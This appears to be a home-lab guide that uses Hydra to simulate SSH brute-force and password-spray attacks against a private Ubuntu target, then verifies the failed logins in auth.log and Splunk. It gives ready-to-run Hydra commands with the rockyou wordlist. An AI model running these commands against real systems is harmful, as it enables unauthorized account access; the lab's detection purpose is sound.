# SSH Brute Force Simulation

Hydra is used to simulate SSH password brute-force attacks against the Ubuntu target machine.

---

## Lab Environment

| Field | Value |
|---|---|
| Attacker IP | `192.168.50.20` (Kali Linux) |
| Target IP | `192.168.50.10` (Ubuntu — `urstest`) |
| Target Port | `22` |
| Target Username | `testuser`, `student` |
| Wordlist | `/usr/share/wordlists/rockyou.txt` |

---

## Basic Brute Force — Single Username

```bash
hydra -l testuser -P /usr/share/wordlists/rockyou.txt ssh://192.168.50.10 -t 4
```

**Parameters**

| Flag | Meaning |
|---|---|
| `-l testuser` | Single target username |
| `-P rockyou.txt` | Password wordlist |
| `ssh://` | Protocol and target IP |
| `-t 4` | Number of parallel tasks |

---

## Brute Force Against Student Account

```bash
hydra -l student -P /usr/share/wordlists/rockyou.txt ssh://192.168.50.10 -t 4 -vV
```

`-vV` shows each attempt in real time — useful for confirming attacks are reaching the target.

---

## Username Enumeration with Password Spray

Spray a single common password across many usernames to generate `Invalid user` events:

```bash
hydra -L /usr/share/wordlists/metasploit/unix_users.txt \
      -p password123 \
      ssh://192.168.50.10 \
      -t 4 -vV
```

This generated the following usernames in the lab logs:
`admin`, `administrator`, `ansible`, `adm`, `azureuser`, `ec2-user`, `ftp`, `guest`, `info`, `mysql`, `oracle`, `pi`, `puppet`, `test`, `user`

---

## Gunzip rockyou.txt (if needed)

```bash
sudo gunzip /usr/share/wordlists/rockyou.txt.gz
```

---

## Expected Log Output in auth.log

```
Mar 8 04:47:51 urstest sshd[19321]: Failed password for testuser from 192.168.50.20 port 42312 ssh2
Mar 8 04:47:51 urstest sshd[19323]: Invalid user admin from 192.168.50.20 port 43486
Mar 8 04:47:51 urstest sshd[19330]: Invalid user administrator from 192.168.50.20 port 43548
Mar 8 04:47:51 urstest sshd[19324]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=192.168.50.20
Mar 8 04:47:55 urstest sshd[19357]: Failed password for invalid user azureuser from 192.168.50.20 port 43634 ssh2
Mar 8 04:47:55 urstest sshd[19359]: Failed password for invalid user ec2-user from 192.168.50.20 port 43658 ssh2
```

---

## Verify in Splunk

```spl
index=main source="/var/log/auth.log" "Failed password"
| rex field=_raw "from (?<src_ip>\d+\.\d+\.\d+\.\d+)"
| stats count by src_ip
| sort -count
```

Expected result: `192.168.50.20` with 400+ events.

---

## Notes

- Keep `-t` at 4 or below to avoid disrupting the SSH service
- The `MaxStartups throttling` message in logs (`sshd[710]: error: beginning MaxStartups throttling`) confirms the attack volume was high enough to trigger SSH connection limits
- All 442 total attack events in this lab originated from `192.168.50.20`
